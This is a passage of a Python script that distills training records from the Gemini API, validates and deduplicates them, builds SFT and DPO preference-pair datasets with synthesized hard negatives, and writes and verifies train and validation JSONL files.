                    if final_parsed.scheme.lower() != "https" or not final_parsed.hostname:
                        raise RuntimeError(f"Unsafe Gemini final URL scheme: {final_parsed.scheme!r}")
                    raw_resp = json.loads(resp.read().decode("utf-8"))
                dt = time.monotonic() - t0
                cands = raw_resp.get("candidates") or []
                parts = (cands[0].get("content") or {}).get("parts") or [] if cands else []
                text = "\n".join(str(p.get("text") or "") for p in parts if isinstance(p, dict)).strip()
                obj, errs = parse_json_object(text)
                if obj is None:
                    raise ValueError("; ".join(errs))
                return obj, dt
            except urllib.error.HTTPError as exc:
                code = int(exc.code)
                retry_after = exc.headers.get("Retry-After") if exc.headers else None
                try:
                    exc.close()
                except Exception:
                    # Best-effort close of HTTP error response stream.
                    pass
                if code in {401, 403}:
                    raise PermissionError(f"Gemini authentication failed (HTTP {code}).") from None
                last_err = f"HTTP {code}"
                if code in _RETRYABLE_HTTP_CODES and attempt < self.max_retries:
                    delay = min(30.0, (1.5 ** attempt) * 1.2 + random.uniform(0.0, 0.8))
                    if retry_after and retry_after.strip().isdigit():
                        delay = max(delay, min(60.0, float(retry_after.strip())))
                    if code == 429:
                        self._bump_rate_limit(delay)
                    else:
                        time.sleep(delay)
                    continue
                raise RuntimeError(f"Gemini request failed ({last_err}).") from None
            except (urllib.error.URLError, TimeoutError, OSError) as exc:
                last_err = type(exc).__name__
                if attempt < self.max_retries:
                    time.sleep(min(20.0, (1.5 ** attempt) * 1.0 + random.uniform(0.0, 0.6)))
                    continue
                raise RuntimeError(f"Gemini network error ({last_err}).") from None
            except (json.JSONDecodeError, ValueError) as exc:
                raise RuntimeError(f"Gemini JSON parse failure: {exc}") from None

        raise RuntimeError(f"Gemini request failed after retries ({last_err}).")


def _load_cache(cache_path: Path) -> list[dict[str, Any]]:
    if not cache_path.is_file():
        return []
    valid: list[dict[str, Any]] = []
    skipped = 0
    for rec in load_jsonl(cache_path):
        if not validate_record(rec):
            valid.append(rec)
        else:
            skipped += 1
    if skipped:
        print(f"Warning: skipped {skipped} invalid row(s) found in cache {cache_path}.", file=sys.stderr)
    return valid


def _infer_slice_name(rec: dict[str, Any]) -> str:
    raw = str(rec.get("slice") or "").strip()
    if raw in SLICE_BY_NAME:
        return raw
    task = str(rec.get("task") or "")
    msgs = rec.get("messages") or []
    asst_obj, _ = parse_json_object(str(msgs[-1].get("content") or "")) if msgs else (None, [])
    if asst_obj and is_advisor_escalation(asst_obj):
        if task == "setup":
            return "setup_escalate"
        if task == "get_auto_select":
            return "get_auto_select_escalate"
        if task == "warn_untrusted":
            return "warn_untrusted_escalate"
        if task == "ask":
            return "ask_escalate"
        return "audit_debug_escalate"
    if task == "ask" and asst_obj:
        recs = asst_obj.get("recommendations") or []
        if any(isinstance(r, dict) and r.get("installable") is False for r in recs):
            return "ask_manual"
        return "ask_positive"
    if task == "setup":
        return "setup_offline"
    return task if task in SLICE_BY_NAME else "get_auto_select"


def _finalize_teacher_item(
    spec: SliceSpec,
    eff_task: str,
    sub_hint: str,
    raw_item: Any,
    local_rng: random.Random,
) -> tuple[dict[str, Any] | None, str]:
    """Validate one teacher item (single or inside a batch) and attach validated/synthesized DPO rejected."""
    if not isinstance(raw_item, dict):
        return None, "INVALID:item is not a JSON object"
    u_val = raw_item.get("user")
    a_val = raw_item.get("assistant")
    r_val = raw_item.get("rejected")
    if isinstance(a_val, str):
        parsed_a, _ = parse_json_object(a_val)
        if parsed_a is not None:
            a_val = parsed_a
    if eff_task != "ask" and isinstance(u_val, str):
        parsed_u, _ = parse_json_object(u_val)
        if parsed_u is not None:
            u_val = parsed_u
    if isinstance(r_val, str):
        parsed_r, _ = parse_json_object(r_val)
        if parsed_r is not None:
            r_val = parsed_r
    if u_val is None or not isinstance(a_val, dict):
        return None, "INVALID:missing user/assistant keys"

    if spec.escalate and is_advisor_escalation(a_val):
        a_val.setdefault("advisor_model", ADVISOR_MODEL)
        a_val.setdefault("task", eff_task)

    sem_errs = _validate_distilled_semantics(spec, eff_task, u_val, a_val, sub_hint)
    if sem_errs:
        return None, f"INVALID:{'; '.join(sem_errs[:2])}"

    user_str = json.dumps(u_val, ensure_ascii=False) if isinstance(u_val, (dict, list)) else str(u_val).strip()
    asst_str = json.dumps(a_val, ensure_ascii=False)

    teacher_rej_ok, teacher_cat = _is_quality_rejected(eff_task, u_val, a_val, r_val)
    if teacher_rej_ok:
        rej_obj = r_val
        dpo_cat = teacher_cat
        used_teacher_dpo = True
    else:
        rej_obj, dpo_cat = synthesize_hard_negative(eff_task, u_val, a_val, rng=local_rng)
        used_teacher_dpo = False
    rej_str = json.dumps(rej_obj, ensure_ascii=False)

    pkey = _prompt_key(eff_task, user_str)
    rec_candidate = {
        "task": eff_task,
        "slice": spec.name,
        "dpo_category": dpo_cat,
        "used_teacher_dpo": used_teacher_dpo,
        "split_hint": _stable_split_hint(pkey),
        "messages": [
            {
                "role": "system",
                "content": task_system_prompt(eff_task, offline_standalone=spec.offline_standalone),
            },
            {"role": "user", "content": user_str},
            {"role": "assistant", "content": asst_str},
        ],
        "rejected": rej_str,
    }
    val_errs = validate_record(rec_candidate)
    if val_errs:
        return None, f"INVALID:{'; '.join(val_errs[:2])}"
    return rec_candidate, "OK"


def distill_with_advisor(
    count: int,
    *,
    cache_path: Path,
    existing_records: list[dict[str, Any]],
    seed_records: list[dict[str, Any]],
    append_mode: bool = False,
    workers: int = 4,
    rpm: float = 0.0,
    batch_size: int = 1,
    temperature: float = 0.9,
    max_retries_per_slot: int = 3,
    rng_seed: int = 42,
) -> tuple[list[dict[str, Any]], dict[str, Any]]:
    """Concurrently distill stratified schema-verified records and checkpoint to `cache_path`."""
    api_key = _load_gemini_api_key()
    if not api_key:
        raise RuntimeError("No Gemini API key found (set GEMINI_API_KEY or configure `orbo auth`).")

    eff_batch_size = max(1, min(10, int(batch_size)))
    req_timeout = max(45, 25 + 15 * eff_batch_size) if eff_batch_size > 1 else 45
    client = GeminiDistillClient(api_key, temperature=temperature, timeout=req_timeout, rpm=rpm)
    existing_slice_counts: Counter[str] = Counter(_infer_slice_name(r) for r in existing_records)
    plan = plan_slice_counts(count, existing_slice_counts, append_mode=append_mode)
    total_needed = sum(plan.values())
    if total_needed == 0:
        print(f"Cache already satisfies requested target ({len(existing_records)} records); nothing new to distill.")
        return [], {
            "requested": count,
            "planned_new": 0,
            "batch_size": eff_batch_size,
            "api_calls": 0,
            "rows_per_call": 0.0,
            "attempted": 0,
            "accepted": 0,
            "rejected_validation": 0,
            "duplicates": 0,
            "errors": 0,
            "elapsed_sec": 0.0,
            "rows_per_min": 0.0,
            "avg_latency_sec": 0.0,
            "pass_rate_pct": 100.0,
            "teacher_dpo_kept": 0,
            "synth_dpo_used": 0,
            "plan": plan,
        }

    # Build deduplication sets across seed + existing cache.
    seen_ids: set[str] = set()
    seen_prompts: set[str] = set()
    for r in (*seed_records, *existing_records):
        if r.get("id"):
            seen_ids.add(str(r["id"]))
        msgs = r.get("messages") or []
        if len(msgs) >= 2:
            seen_prompts.add(_prompt_key(str(r.get("task") or ""), str(msgs[1].get("content") or "")))

    # Interleave slots across slices so partial checkpoints stay stratified.
    queue_slots: list[tuple[SliceSpec, int, int]] = []  # (spec, slot_idx, attempt_num)
    max_len = max(plan.values())
    for round_idx in range(max_len):
        for spec in SLICE_SPECS:
            if round_idx < plan[spec.name]:
                queue_slots.append((spec, existing_slice_counts[spec.name] + round_idx + 1, 0))

    pending_chunks: list[list[tuple[SliceSpec, int, int]]] = _pack_batch_chunks(queue_slots, eff_batch_size)

    cache_path.parent.mkdir(parents=True, exist_ok=True)
    lock = threading.Lock()
    new_records: list[dict[str, Any]] = []
    stats = {
        "requested": count,
        "planned_new": total_needed,
        "batch_size": eff_batch_size,
        "api_calls": 0,
        "attempted": 0,
        "accepted": 0,
        "rejected_validation": 0,
        "duplicates": 0,
        "errors": 0,
        "teacher_dpo_kept": 0,
        "synth_dpo_used": 0,
        "plan": plan,
    }
    latencies: list[float] = []
    failure_samples: list[str] = []
    t_start = time.monotonic()
    auth_fatal: list[str] = []
    seq_counter = len(existing_records)

    def _run_chunk(
        chunk: list[tuple[SliceSpec, int, int]],
    ) -> tuple[list[tuple[SliceSpec, int, int, dict[str, Any] | None, str]], float]:
        if len(chunk) == 1 and eff_batch_size == 1:
            spec, slot_idx, attempt_num = chunk[0]
            local_rng = random.Random(
                rng_seed * 100003 + slot_idx * 97 + attempt_num * 31 + (zlib.crc32(spec.name.encode("utf-8")) % 997)
            )
            eff_task, sub_hint, sys_inst, user_prompt = _build_distill_prompt(spec, slot_idx, local_rng)
            try:
                raw, dt = client.generate_json(sys_inst, user_prompt)
            except PermissionError as exc:
                return [(spec, slot_idx, attempt_num, None, f"AUTH_FATAL:{exc}")], 0.0
            except Exception as exc:
                return [(spec, slot_idx, attempt_num, None, f"ERROR:{exc}")], 0.0
            rec_cand, status = _finalize_teacher_item(spec, eff_task, sub_hint, raw, local_rng)
            return [(spec, slot_idx, attempt_num, rec_cand, status)], dt

        meta, sys_inst, user_prompt = _build_batch_prompt(chunk, rng_seed)
        try:
            raw, dt = client.generate_json(sys_inst, user_prompt)
        except PermissionError as exc:
            return [(s, si, an, None, f"AUTH_FATAL:{exc}") for s, si, an, _, _, _ in meta], 0.0
        except Exception as exc:
            return [(s, si, an, None, f"ERROR:{exc}") for s, si, an, _, _, _ in meta], 0.0

        items_raw = raw.get("items")
        if not isinstance(items_raw, list):
            return [
                (s, si, an, None, "INVALID:batch response missing 'items' list")
                for s, si, an, _, _, _ in meta
            ], dt

        mapped: dict[int, Any] = {}
        unindexed: list[Any] = []
        for entry in items_raw:
            idx_val = entry.get("index") if isinstance(entry, dict) else None
            if isinstance(idx_val, int) and not isinstance(idx_val, bool) and 1 <= idx_val <= len(meta) and (idx_val - 1) not in mapped:
                mapped[idx_val - 1] = entry
            else:
                unindexed.append(entry)
        for pos in range(len(meta)):
            if pos not in mapped and unindexed:
                mapped[pos] = unindexed.pop(0)

        results: list[tuple[SliceSpec, int, int, dict[str, Any] | None, str]] = []
        for pos, (spec, slot_idx, attempt_num, eff_task, sub_hint, local_rng) in enumerate(meta):
            entry = mapped.get(pos)
            if entry is None:
                results.append((spec, slot_idx, attempt_num, None, "INVALID:batch omitted item"))
                continue
            rec_cand, status = _finalize_teacher_item(spec, eff_task, sub_hint, entry, local_rng)
            results.append((spec, slot_idx, attempt_num, rec_cand, status))
        return results, dt

    retry_slots: list[tuple[SliceSpec, int, int]] = []
    max_workers = max(1, min(16, workers))
    progress_step = 1 if (total_needed <= 30 and eff_batch_size == 1) else (5 if total_needed <= 50 else 10)
    last_printed = 0

    with cache_path.open("a", encoding="utf-8") as cache_fh, ThreadPoolExecutor(max_workers=max_workers) as pool:
        in_flight: dict[Future[Any], list[tuple[SliceSpec, int, int]]] = {}

        def _submit_more() -> None:
            nonlocal pending_chunks, retry_slots
            if not pending_chunks and retry_slots:
                pending_chunks = _pack_batch_chunks(retry_slots, eff_batch_size)
                retry_slots = []
            while pending_chunks and len(in_flight) < max_workers and not auth_fatal:
                chunk = pending_chunks.pop(0)
                fut = pool.submit(_run_chunk, chunk)
                in_flight[fut] = chunk

        _submit_more()
        while in_flight:
            done_set, _ = wait(in_flight.keys(), return_when=FIRST_COMPLETED)
            for fut in done_set:
                in_flight.pop(fut)
                item_results, dt = fut.result()
                with lock:
                    stats["api_calls"] += 1
                    if dt > 0:
                        latencies.append(dt)
                    for spec, slot_idx, attempt_num, rec, status in item_results:
                        stats["attempted"] += 1
                        if status.startswith("AUTH_FATAL:"):
                            auth_fatal.append(status.removeprefix("AUTH_FATAL:"))
                            continue
                        if rec is not None:
                            pkey = _prompt_key(rec["task"], rec["messages"][1]["content"])
                            if pkey in seen_prompts:
                                stats["duplicates"] += 1
                                if attempt_num < max_retries_per_slot:
                                    retry_slots.append((spec, slot_idx, attempt_num + 1))
                                continue
                            seq_counter += 1
                            rid = f"distill-{spec.name}-{seq_counter:05d}"
                            while rid in seen_ids:
                                seq_counter += 1
                                rid = f"distill-{spec.name}-{seq_counter:05d}"
                            seen_ids.add(rid)
                            seen_prompts.add(pkey)
                            used_t = bool(rec.pop("used_teacher_dpo", False))
                            rec = {"id": rid, **rec}
                            cache_fh.write(json.dumps(rec, ensure_ascii=False) + "\n")
                            cache_fh.flush()
                            new_records.append(rec)
                            stats["accepted"] += 1
                            if used_t:
                                stats["teacher_dpo_kept"] += 1
                            else:
                                stats["synth_dpo_used"] += 1
                        else:
                            if status.startswith("INVALID:"):
                                stats["rejected_validation"] += 1
                            else:
                                stats["errors"] += 1
                            if len(failure_samples) < 8:
                                failure_samples.append(f"{spec.name}#{slot_idx}: {status}")
                            if attempt_num < max_retries_per_slot and not auth_fatal:
                                retry_slots.append((spec, slot_idx, attempt_num + 1))
                    if (stats["accepted"] - last_printed >= progress_step) or (stats["accepted"] == total_needed and stats["accepted"] != last_printed):
                        last_printed = stats["accepted"]
                        elapsed = max(0.001, time.monotonic() - t_start)
                        rpm_live = stats["accepted"] * 60.0 / elapsed
                        print(
                            f"  [distill] {stats['accepted']}/{total_needed} accepted "
                            f"(calls={stats['api_calls']}, attempt={stats['attempted']}, "
                            f"invalid={stats['rejected_validation']}, dup={stats['duplicates']}, "
                            f"err={stats['errors']}, {rpm_live:.1f} rows/min)",
                            flush=True,
                        )
            _submit_more()

    if auth_fatal:
        raise RuntimeError(auth_fatal[0])

    elapsed = max(0.001, time.monotonic() - t_start)
    stats["elapsed_sec"] = round(elapsed, 2)
    stats["rows_per_min"] = round(stats["accepted"] * 60.0 / elapsed, 1)
    stats["rows_per_call"] = round(stats["accepted"] / max(1, stats["api_calls"]), 2)
    stats["avg_latency_sec"] = round(sum(latencies) / len(latencies), 2) if latencies else 0.0
    stats["pass_rate_pct"] = round(
        100.0 * stats["accepted"] / max(1, stats["accepted"] + stats["rejected_validation"]),
        1,
    )
    stats["failure_samples"] = failure_samples
    return new_records, stats


def _sanitize_cache_dpo(records: list[dict[str, Any]], *, rng_seed: int = 42) -> tuple[list[dict[str, Any]], int]:
    """Replace any cached `rejected` entries exhibiting meta-label leaks or missing task keys."""
    rng = random.Random(rng_seed + 7919)
    replaced = 0
    out: list[dict[str, Any]] = []
    for rec in records:
        task = str(rec.get("task") or "")
        msgs = rec.get("messages") or []
        if len(msgs) < 3:
            out.append(rec)
            continue
        asst_obj, _ = parse_json_object(str(msgs[-1].get("content") or ""))
        if asst_obj is None:
            out.append(rec)
            continue
        u_raw = str(msgs[1].get("content") or "")
        try:
            u_val: Any = json.loads(u_raw)
        except (json.JSONDecodeError, TypeError):
            u_val = u_raw
        rej_raw = rec.get("rejected")
        needs_replace = False
        if isinstance(rej_raw, str) and rej_raw.strip():
            rej_obj, _ = parse_json_object(rej_raw)
            if rej_obj is None:
                needs_replace = True
            else:
                ok_rej, _ = _is_quality_rejected(task, u_val, asst_obj, rej_obj)
                if not ok_rej:
                    # Keep legitimate non-meta teacher negatives unless they have giveaway text or off-schema keys.
                    rej_text = json.dumps(rej_obj, ensure_ascii=False)
                    if _META_LEAK_RE.search(rej_text) or not _has_required_task_keys(task, rej_obj):
                        needs_replace = True
        else:
            needs_replace = True
        if needs_replace:
            new_rej, new_cat = synthesize_hard_negative(task, u_val, asst_obj, rng=rng)
            updated = dict(rec)
            updated["rejected"] = json.dumps(new_rej, ensure_ascii=False)
            updated["dpo_category"] = new_cat
            out.append(updated)
            replaced += 1
        else:
            out.append(rec)
    return out, replaced


def _verify_output_files(out_dir: Path) -> None:
    """Re-read and strictly validate train.jsonl, val.jsonl, dpo_pairs.jsonl, and dpo_val.jsonl."""
    train_rows = load_jsonl(out_dir / "train.jsonl")
    val_rows = load_jsonl(out_dir / "val.jsonl")
    dpo_train_rows = load_jsonl(out_dir / "dpo_pairs.jsonl")
    dpo_val_path = out_dir / "dpo_val.jsonl"
    dpo_val_rows = load_jsonl(dpo_val_path) if dpo_val_path.is_file() else []

    seen_prompt_keys: set[str] = set()
    val_ids: set[str] = set()
    val_prompt_keys: set[str] = set()
    for split_name, rows in (("train", train_rows), ("val", val_rows)):
        for row in rows:
            errs = validate_record(row)
            if errs:
                raise RuntimeError(f"{split_name}.jsonl row {row.get('id')}: {'; '.join(errs)}")
            pk = _prompt_key(str(row["task"]), str(row["messages"][1]["content"]))
            if pk in seen_prompt_keys:
                raise RuntimeError(f"Duplicate prompt detected across SFT splits: {row.get('id')}")
            seen_prompt_keys.add(pk)
            if split_name == "val":
                if row.get("id") is not None:
                    val_ids.add(str(row.get("id")))
                val_prompt_keys.add(pk)

    dpo_train_ids: set[str] = set()
    for dpo_name, rows in (("dpo_pairs.jsonl", dpo_train_rows), ("dpo_val.jsonl", dpo_val_rows)):
        for row in rows:
            task = str(row.get("task") or "")
            if task not in SUPPORTED_TASKS:
                raise RuntimeError(f"{dpo_name} invalid task {task!r} on {row.get('id')}")
            prompt = row.get("prompt")
            chosen = row.get("chosen")
            rejected = row.get("rejected")
            if not (isinstance(prompt, list) and len(prompt) >= 2 and isinstance(chosen, list) and len(chosen) == 1 and isinstance(rejected, list) and len(rejected) == 1):
                raise RuntimeError(f"{dpo_name} malformed conversation fields on {row.get('id')}")
            c_obj, c_errs = parse_json_object(str(chosen[0].get("content") or ""))
            if c_obj is None or c_errs:
                raise RuntimeError(f"{dpo_name} invalid chosen JSON on {row.get('id')}: {c_errs}")
            s_errs = validate_task_output(task, c_obj)
            if s_errs:
                raise RuntimeError(f"{dpo_name} chosen failed schema on {row.get('id')}: {s_errs}")
            r_obj, r_errs = parse_json_object(str(rejected[0].get("content") or ""))
            if r_obj is None or r_errs:
                raise RuntimeError(f"{dpo_name} invalid rejected JSON on {row.get('id')}: {r_errs}")
            if json.dumps(c_obj, sort_keys=True) == json.dumps(r_obj, sort_keys=True):
                raise RuntimeError(f"{dpo_name} chosen == rejected on {row.get('id')}")
            pk = _prompt_key(task, str(prompt[1].get("content") or ""))
            rid = str(row.get("id") or "")
            if dpo_name == "dpo_pairs.jsonl":
                if rid and rid in val_ids:
                    raise RuntimeError(f"dpo_pairs.jsonl leaks val ID {rid!r}")
                if pk in val_prompt_keys:
                    raise RuntimeError(f"dpo_pairs.jsonl leaks val prompt on {rid!r}")
                if rid:
                    dpo_train_ids.add(rid)
            else:
                if rid and rid in dpo_train_ids:
                    raise RuntimeError(f"dpo_val.jsonl overlaps dpo_pairs.jsonl ID {rid!r}")


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="Validate & build stratified SFT/DPO datasets for `roob`.")
    parser.add_argument("--seed", type=Path, default=DEFAULT_SEED_FILE, help="Input seed JSONL path")
    parser.add_argument("--out-dir", type=Path, default=DEFAULT_OUT_DIR, help="Output directory for train/val/dpo JSONL")
    parser.add_argument("--cache-file", type=Path, default=None, help="Resumable distillation cache JSONL (default: <out-dir>/distill_cache.jsonl)")
    parser.add_argument("--distill", type=int, default=0, help="Target total distilled rows (or additional rows when --append is set)")
    parser.add_argument("--append", action="store_true", help="Append --distill N fresh rows onto existing cache instead of resuming to N total")
    parser.add_argument("--fresh", action="store_true", help="Ignore/reset existing distillation cache before running")
    parser.add_argument("--no-cache", action="store_true", help="Build strictly from seed file without reading distill_cache.jsonl")
    parser.add_argument("--workers", type=int, default=4, help="Concurrent Gemini distillation workers (1..16)")
    parser.add_argument("--rpm", type=float, default=0.0, help="Optional max requests/minute pacing (e.g. 14 for free-tier keys; 0=uncapped)")
    parser.add_argument("--batch-size", type=int, default=1, help="Rows requested per Gemini API call (1..10; 4-5 recommended under RPM caps)")
    parser.add_argument("--temperature", type=float, default=0.9, help="Teacher sampling temperature for diversity")
    parser.add_argument("--max-retries-per-slot", type=int, default=3, help="Max retries per slot on validation/transient error")
    parser.add_argument("--rng-seed", type=int, default=42, help="Deterministic RNG seed for scenario rotation and DPO synthesis")
    parser.add_argument("--synth-seed-dpo", action="store_true", help="Also synthesize hard negatives for seed rows lacking `rejected` (output only; seed file unchanged)")
    parser.add_argument("--plan", type=int, default=0, help="Print stratified slice plan for N rows and exit without API calls")
    parser.add_argument("--validate-only", action="store_true", help="Validate seed dataset without writing output files")
    args = parser.parse_args(argv)

    cache_path = args.cache_file or (args.out_dir / CACHE_FILENAME)

    if args.plan > 0:
        existing_for_plan: Counter[str] = Counter()
        if not args.fresh and not args.no_cache and cache_path.is_file():
            existing_for_plan = Counter(_infer_slice_name(r) for r in _load_cache(cache_path))
        planned = plan_slice_counts(args.plan, existing_for_plan, append_mode=args.append)
        print(json.dumps({"total_planned_new": sum(planned.values()), "existing_cached": sum(existing_for_plan.values()), "slices": planned}, indent=2))
        return 0

    seed_records = load_jsonl(args.seed)
    failures: list[str] = []
    seed_task_counts: Counter[str] = Counter()
    for rec in seed_records:
        rid = str(rec.get("id") or "?")
        errs = validate_record(rec)
        if errs:
            failures.append(f"{rid}: {'; '.join(errs)}")
        else:
            seed_task_counts[str(rec.get("task"))] += 1

    if failures:
        print("Validation FAILED:", file=sys.stderr)
        for line in failures:
            print(f"  - {line}", file=sys.stderr)
        return 1

    if args.validate_only:
        print(f"Validated {len(seed_records)} records across {len(seed_task_counts)} tasks: {dict(sorted(seed_task_counts.items()))}")
        return 0

    if args.fresh and cache_path.is_file():
        cache_path.unlink()

    cached_records: list[dict[str, Any]] = []
    if not args.no_cache and not args.fresh and cache_path.is_file():
        cached_records = _load_cache(cache_path)
        cached_records, sanitized_cnt = _sanitize_cache_dpo(cached_records, rng_seed=args.rng_seed)
        if sanitized_cnt:
            write_jsonl(cache_path, cached_records)
            print(f"Sanitized {sanitized_cnt} cached DPO rejected completion(s) in {cache_path}.")

    distill_stats: dict[str, Any] | None = None
    if args.distill > 0:
        new_recs, distill_stats = distill_with_advisor(
            args.distill,
            cache_path=cache_path,
            existing_records=cached_records,
            seed_records=seed_records,
            append_mode=args.append,
            workers=args.workers,
            rpm=args.rpm,
            batch_size=args.batch_size,
            temperature=args.temperature,
            max_retries_per_slot=args.max_retries_per_slot,
            rng_seed=args.rng_seed,
        )
        cached_records.extend(new_recs)
        print(
            f"Distilled {distill_stats['accepted']}/{distill_stats.get('planned_new', 0)} new record(s) from {ADVISOR_MODEL} "
            f"(batch_size={distill_stats['batch_size']}, calls={distill_stats['api_calls']}, "
            f"rows/call={distill_stats['rows_per_call']}, "
            f"schema_pass={distill_stats.get('pass_rate_pct', 100.0)}%, "
            f"elapsed={distill_stats['elapsed_sec']}s, "
            f"throughput={distill_stats['rows_per_min']} rows/min, "
            f"avg_call_latency={distill_stats['avg_latency_sec']}s, "
            f"dpo_teacher={distill_stats['teacher_dpo_kept']}, "
            f"dpo_synth={distill_stats['synth_dpo_used']})."
        )
        if distill_stats.get("failure_samples"):
            print("Sample rejected/errored attempts:")
            for sample in distill_stats["failure_samples"]:
                print(f"  - {sample}")

    # Deduplicate merged seed + cache (seed takes precedence).
    all_records: list[dict[str, Any]] = []
    seen_prompts: set[str] = set()
    seen_ids: set[str] = set()
    dedup_skipped = 0
    for rec in (*seed_records, *cached_records):
        rid = str(rec.get("id") or "")
        pk = _prompt_key(str(rec.get("task") or ""), str(rec["messages"][1]["content"]))
        if pk in seen_prompts or (rid and rid in seen_ids):
            dedup_skipped += 1
            continue
        seen_prompts.add(pk)
        if rid:
            seen_ids.add(rid)
        all_records.append(rec)

    rng_seed_dpo = random.Random(args.rng_seed)
    task_counts: Counter[str] = Counter()
    esc_count = 0
    dpo_cat_counts: Counter[str] = Counter()
    dpo_val_cat_counts: Counter[str] = Counter()
    train_rows: list[dict[str, Any]] = []
    val_rows: list[dict[str, Any]] = []
    dpo_rows: list[dict[str, Any]] = []
    dpo_val_rows: list[dict[str, Any]] = []
    seed_id_set = {str(r.get("id") or "") for r in seed_records}

    for rec in all_records:
        task = str(rec["task"])
        msgs = rec["messages"]
        asst_obj, _ = parse_json_object(str(msgs[-1]["content"]))
        assert asst_obj is not None
        task_counts[task] += 1
        if is_advisor_escalation(asst_obj):
            esc_count += 1

        split_hint = "val" if str(rec.get("split_hint") or "train") == "val" else "train"
        sft_obj = {"messages": msgs, "task": task, "id": rec.get("id"), "split_hint": split_hint}
        if split_hint == "val":
            val_rows.append(sft_obj)
        else:
            train_rows.append(sft_obj)

        rej_raw = rec.get("rejected")
        dpo_cat = str(rec.get("dpo_category") or "")
        dpo_item: dict[str, Any] | None = None
        if isinstance(rej_raw, str) and rej_raw.strip():
            rej_obj, _ = parse_json_object(rej_raw)
            if rej_obj is not None and json.dumps(rej_obj, sort_keys=True) != json.dumps(asst_obj, sort_keys=True):
                if not dpo_cat:
                    dpo_cat = _classify_dpo_category(task, asst_obj, rej_obj)
                dpo_item = {
                    "id": rec.get("id"),
                    "task": task,
                    "prompt": msgs[:-1],
                    "chosen": [msgs[-1]],
                    "rejected": [{"role": "assistant", "content": rej_raw}],
                    "category": dpo_cat,
                }
        elif args.synth_seed_dpo or str(rec.get("id") or "") not in seed_id_set:
            u_raw = str(msgs[1]["content"])
            try:
                u_val: Any = json.loads(u_raw)
            except (json.JSONDecodeError, TypeError):
                u_val = u_raw
            rej_obj, dpo_cat = synthesize_hard_negative(task, u_val, asst_obj, rng=rng_seed_dpo)
            dpo_item = {
                "id": rec.get("id"),
                "task": task,
                "prompt": msgs[:-1],
                "chosen": [msgs[-1]],
                "rejected": [{"role": "assistant", "content": json.dumps(rej_obj, ensure_ascii=False)}],
                "category": dpo_cat,
            }

        if dpo_item is not None:
            if split_hint == "val":
                dpo_val_rows.append(dpo_item)
                dpo_val_cat_counts[dpo_cat] += 1
            else:
                dpo_rows.append(dpo_item)
                dpo_cat_counts[dpo_cat] += 1

    write_jsonl(args.out_dir / "train.jsonl", train_rows)
    write_jsonl(args.out_dir / "val.jsonl", val_rows)
    write_jsonl(args.out_dir / "dpo_pairs.jsonl", dpo_rows)
    write_jsonl(args.out_dir / "dpo_val.jsonl", dpo_val_rows)
    _verify_output_files(args.out_dir)

    print(
        f"Validated {len(all_records)} records ({esc_count} advisor-escalation, {dedup_skipped} deduped) "
        f"across {len(task_counts)} tasks: {dict(sorted(task_counts.items()))}"
    )
    print(f"DPO train categories ({len(dpo_rows)} pairs): {dict(sorted(dpo_cat_counts.items()))}")
    print(f"DPO val categories ({len(dpo_val_rows)} pairs): {dict(sorted(dpo_val_cat_counts.items()))}")
    print(
        f"Wrote train={len(train_rows)}, val={len(val_rows)}, dpo_pairs={len(dpo_rows)}, dpo_val={len(dpo_val_rows)} "
        f"into {args.out_dir} (post-write verified)"
    )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
